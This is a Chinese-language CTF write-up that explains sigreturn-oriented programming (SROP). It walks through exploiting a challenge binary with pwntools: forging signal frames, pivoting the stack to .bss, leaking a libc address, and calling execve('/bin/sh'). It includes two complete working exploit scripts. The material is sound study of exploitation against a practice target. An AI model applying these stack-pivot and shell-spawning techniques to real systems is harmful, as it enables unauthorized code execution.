久闻SROP大名! 
听说可以一次性重置全部寄存器,来了解一下吧

# SROP原理
这里的S并不是super嗷,是sigreturn(系统调用)
SROP正是利用了linux中的signal机制,从而篡改了所有的寄存器

## signal
signal是linux中进程之间或者是系统内核和进程之间互相传递信息的一种方法.
当系统内核向某个进程发送了一个signal的时候,这个进程会先被挂起,随后进入内核态先执行内核的函数.
这里既然需要执行其他的函数,那就要保存上下文,也就是所有的寄存器,--这里内核会把所有的寄存器的值压到栈中,还有其他的一些关于signal调用的信息一起,组成了一段栈上的内存,被称为**signal frame**
然后再执行完毕以后,系统会调用syscall:15这个函数--`rt_sigreturn`. 作用是将栈上的frame再加载回寄存器中恢复上下文,然后继续执行原程序

总结一下:
```
内核构造 Signal Frame
        ↓
执行信号处理函数
        ↓
rt_sigreturn
        ↓
恢复寄存器
        ↓
继续执行原程序
```

## 伪造frame
SROP成立的原因是:
- 系统将frame放到了用户空间(栈)
- 在重载的时候没有检查机制
所以我们可以通过在栈上伪造frame,再调用syscall:15就能写入全部的寄存器

pwntool对此提供了非常好用的函数: `SigreturnFrame()`,使用它可以创建一个frame对象,然后使用诸如`frame.rip = <>`就能写入想要修改寄存器的值 , 完成后使用`bytes`函数转化成二进制就能放到payload里面啦

注意:对于SROP,因为需要重置全部的寄存器,所以rsp这个栈指针也会丢失. 在执行完`rt_sigreturn`以后会在另一个地方新建栈帧,如果还需要ROP就无法从之前payload注入栈中弹出了,需要另想他法
***** 
# 题目分析
用ida看只有两个函数比较重要:vuln和gift
gift函数会返回15这个值:返回值会放到rax里面,帮我们执行syscall
vuln函数只是读取一个值(0x200u)并放到缓冲区里面,但是ida显示缓冲区大小比较奇怪
```c
  __int64 savedregs; // [rsp+0h] [rbp+0h] BYREF
```
前面是int,但后面rsp和rbp的偏移都是0,看汇编确认一下
在gdb中用`disas`命令
```asm
   0x0000000000401190 <+0>:     endbr64
   0x0000000000401194 <+4>:     push   rbp
   0x0000000000401195 <+5>:     mov    rbp,rsp
   0x0000000000401198 <+8>:     mov    rax,0x0
   0x000000000040119f <+15>:    mov    rdi,0x0
   0x00000000004011a6 <+22>:    mov    rsi,rsp
   0x00000000004011a9 <+25>:    mov    edx,0x200
   0x00000000004011ae <+30>:    syscall
   0x00000000004011b0 <+32>:    ret
   0x00000000004011b1 <+33>:    leave
   0x00000000004011b2 <+34>:    ret
   0x00000000004011b3 <+35>:    nop
   0x00000000004011b4 <+36>:    pop    rbp
   0x00000000004011b5 <+37>:    ret
```
可以确认,这里的缓冲区大小是0,不仅如此我们还能发现:
在0x4011b0处,函数直接就ret了,没有经过leave函数!所以这里的vuln函数不仅没有缓冲区,连saved rbp都没有读取,我们写入的数据直接会被ret弹出跳转,那很方便了

大概确认一下流程: 这里gift可以直接将rax置为15,然后调用syscall触发`rt_sigreturn`,重写所有的寄存器,将rax置为59执行系统命令,rip设成syscall跳转执行,似乎会很顺利

但是在写脚本的时候我发现我差了一个重要的东西 : **/bin/sh**字符串!

# 找'/bin/sh'
这里有两个方法都能找到'bin/sh': 
一个是在ret2libc里面用到过的在libc文件里面找--这个方案需要泄露libc基址 ;一个是在直接调用syscall的read将"binsh"写入bss段的已知地址

## libc方案
我们需要重新考虑上面提到的注意事项了
理想中的流程是:
用SROP调用syscall : write输出找到的got表里面已经被load函数的真实地址,
从而计算出libc基址,再结合libc文件找到binsh的偏移,就能算出binsh的地址,
然后再次跳转主函数拿shell

但是这里会遇到一个问题: 使用SROP确实可以调用syscall输出,但是SROP会重置rsp和rbp,导致栈帧位置丢失,所以传进去放在栈上的payload也会丢掉(linux默认会开启ASLR,导致栈的位置是随机的)
 总之,如果不加处理,SROP只能调用一次syscall,然后会因为栈的位置丢失而无法再进行rop链
 
解决这个问题的方法是  : 利用SROP,把栈移到一个我们**已知的,固定的,可写可读的**地方去 -- bss节
### 节中的bss
elf程序在运行时,会把内存分成几个**段**,段中又会分成不同的**节**,段在实际被映射进内存的时候会建立**Memory Mapping**
他们的主要区别是,节是用来储存elf内容和结构的,从编译和连接来描述文件 ; 段是用来描述加载规则的

其中有不少重要的节:
- .rodata r(一般是不可改的字符串常量)
- .text rx 编译后的机器指令 
- .data rw 已初始化数据 (已初始化变量)
- .bss rw 未初始化数据 (未初始化或初始为0的变量)
    elf通常不会保存0数据,而是在映射时提供0初始化内存
- .got got表

这里我们需要利用的是bss,因为bss中一般数据不重要,而且权限是rw方便读写
使用readelf -l查看段 -s 查看节
```
[Nr] Name              Type             Address           Offset
    Size              EntSize          Flags  Link  Info  Align
[26] .bss              NOBITS           0000000000404040  0000c030
    0000000000000030  0000000000000000  WA       0     0     32
```
可以看到.bss节的大小是0x30,地址是0x404040,所以bss节是从0x404040-0x404070

再来看段
```
 Type           Offset             VirtAddr           PhysAddr
                 FileSiz            MemSiz              Flags  Align
 LOAD           0x000000000000be10 0x0000000000403e10 0x0000000000403e10
                 0x0000000000000220 0x0000000000000260  RW     0x1000
                 
 17     .init_array .fini_array .got .got.plt .data .bss
```
可以看到截取出来的这个load段最后就是节的空间 , 
这里有两个siz: filesiz表示文件中这个段的大小,memsiz表示实际映射到内存以后的大小, 为什么实际的会大0x40呢?

>内存映射
    linux在加载elf的时候,内存映射通常以**页**为单位
    在x86中,一页是4kb=4096B=0x1000B
    如果对于映射时不足1页的部分会被浪费掉,无法使用
    注意:CPU 的内存管理单元 MMU 使用页表进行虚拟地址到物理地址的转换,所以即使一页后面没有用完的部分,权限依然和整页相同

这里后面多出的部分就是由于按页,所以会多出很一些空间,而且可读可写,正好可以供我们作为临时存放区

### 构造payload
首先要用ROPgadget找到syscall函数位置,
对于gitf函数,先来看汇编
```asm
   0x000000000040117d <+0>:     endbr64
   0x0000000000401181 <+4>:     push   rbp
   0x0000000000401182 <+5>:     mov    rbp,rsp
   0x0000000000401185 <+8>:     mov    rax,0xf
   0x000000000040118c <+15>:    ret
   0x000000000040118d <+16>:    nop
   0x000000000040118e <+17>:    pop    rbp
   0x000000000040118f <+18>:    ret
```
这里有和vuln一样的问题,在程序中途<+15>的时候就ret走了,没有把rbp弹出,所以这里直接调用gift的话会出直接将rbp作为返回地址,这个函数本身就是有问题的,那它的用处就只剩下借我们提供gadget了
直接从<+8>开始用

地址准备:
```python
syscall = 0x00000000004011ae
ret = 0x000000000040101a
gift =0x0000000000401185
vuln = 0x401190
setbuf_got= 0x404018 #使用gdb的got命令找到的一个got地址
bss = 0x0000000000404080 #从bss后面开始读
```

第一步,用SROP调用read函数,将输入放到已知的bss
```python
f1 = SigreturnFrame()
f1.rax = 0 #read
f1.rdi = 0 #fd
f1.rsi = bss #read放到bss
f1.rdx = 32+2*len(bytes(f1)) #读入的大小
f1.rip= syscall #继续调用syscall
f1.rsp= bss #把栈顶指针指向写入的地方

payload=flat(
    p64(gift),#将rax置15
    p64(syscall),
    bytes(f1)
)
p.send(payload)
```
这里就启动了一个read函数把输入读到bss段,等待下面的输入

第二步,输出找到的那个got函数的真实地址
```python
f2 = SigreturnFrame()
f2.rax = 1 #write
f2.rdi = 1 #fd=1
f2.rsi = setbuf_got
f2.rdx = 8
f2.rip = syscall
f2.rsp = bss + 0x10 + len(bytes(f2))#手动管理栈顶指针,指针向栈底移动两个地址+f2的大小

#和f1相同,只是改一下读的大小,为下一个输入准备
f3 = SigreturnFrame()
f3.rax = 0
f3.rdi = 0
f3.rsi = bss
f3.rdx = 16+len(bytes(f2))
f3.rip = syscall
f3.rsp = bss

payload = flat(
    p64(gift),
    p64(syscall),
    bytes(f2),
    p64(gift),
    p64(syscall),
    bytes(f3)
)
p.send(payload)
aboutlibc = p.recv(8)
```

根据libc文件和传出的真实地址,计算基址
```python
#计算libc基址
libc_base = u64(aboutlibc) - libc.sym['setbuf']
binsh = libc_base + next(libc.search(b"/bin/sh"))
```

最后,终于得到了binsh字符串,我们可以用之前的思路了:syscall:59拿shell
```python
frame = SigreturnFrame()
frame.rax=59
frame.rdi=binsh
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall

payload =flat(
    p64(gift),
    p64(syscall),
    bytes(frame)
) 

p.send(payload)
p.interactive()
```

#### 最后贴一下完整脚本
```python
from pwn import *

context.arch = 'amd64'

syscall = 0x00000000004011ae
ret = 0x000000000040101a
gift =0x0000000000401185
vuln = 0x401190
setbuf_got= 0x404018
bss = 0x0000000000404080

p = process('./vuln')
#p = remote('forward.vidar.club',31643)
libc = ELF("./libc.so.6")
#gdb.attach(p)

#p1 把栈移到已知地址
f1 = SigreturnFrame()
f1.rax = 0 #read
f1.rdi = 0
f1.rsi = bss
f1.rdx = 32+2*len(bytes(f1))
f1.rip= syscall
f1.rsp= bss

payload=flat(
    p64(gift),#将rax置15
    p64(syscall),
    bytes(f1)
)
p.send(payload)

#p2 泄露libc基址
#write(setbuf)
f2 = SigreturnFrame()
f2.rax = 1
f2.rdi = 1
f2.rsi = setbuf_got
f2.rdx = 8
f2.rip = syscall
f2.rsp = bss + 0x10 + len(bytes(f2))
#read()
f3 = SigreturnFrame()
f3.rax = 0
f3.rdi = 0
f3.rsi = bss
f3.rdx = 16+len(bytes(f2))
f3.rip = syscall
f3.rsp = bss

payload = flat(
    p64(gift),
    p64(syscall),
    bytes(f2),
    p64(gift),
    p64(syscall),
    bytes(f3)
)
p.send(payload)
aboutlibc = p.recv(8)

#计算libc基址
libc_base = u64(aboutlibc) - libc.sym['setbuf']
binsh = libc_base + next(libc.search(b"/bin/sh"))

# p3
frame = SigreturnFrame()
frame.rax=59
frame.rdi=binsh
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall

payload =flat(
    p64(gift),
    p64(syscall),
    bytes(frame)
) 

p.send(payload)
p.interactive()
```


## 直接写方案
思路和上面基本相同
栈指针丢失的问题没变,还是要用read写到bss,再手动管理栈指针
```python
from pwn import *

context.arch = 'amd64'

syscall = 0x00000000004011ae
ret = 0x000000000040101a
gift =0x0000000000401185
vuln = 0x401190
setbuf_got= 0x404018
bss = 0x0000000000404080

p = process('./vuln')
#p = remote('forward.vidar.club',31643)
#libc = ELF("./libc.so.6")
#gdb.attach(p)

#p1 把栈移到已知地址
f1 = SigreturnFrame()
f1.rax = 0 #read
f1.rdi = 0
f1.rsi = bss
f1.rdx = 32+2*len(bytes(f1))
f1.rip= syscall
f1.rsp= bss

payload=flat(
    p64(gift),#将rax置15
    p64(syscall),
    bytes(f1)
)
p.send(payload)

#p2 将bish写入bss
#read()
f3 = SigreturnFrame()
f3.rax = 0
f3.rdi = 0
f3.rsi = bss
f3.rdx = 16+len(bytes(f3))
f3.rip = syscall
f3.rsp = bss

binsh = b'/bin/sh\x00'
payload = flat(
    p64(gift),
    p64(syscall),
    bytes(f3),
    binsh#将binsh写入
)
p.send(payload)


# p3
frame = SigreturnFrame()
frame.rax=59
frame.rdi=bss+16+len(bytes(f3))
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall

payload =flat(
    p64(gift),
    p64(syscall),
    bytes(frame)
) 

p.send(payload)
p.interactive()
```
注意这里写入binsh的时候,因为是写入的是字符串而不是地址,所以只用b转成二进制就行了
完成!(=￣ω￣=)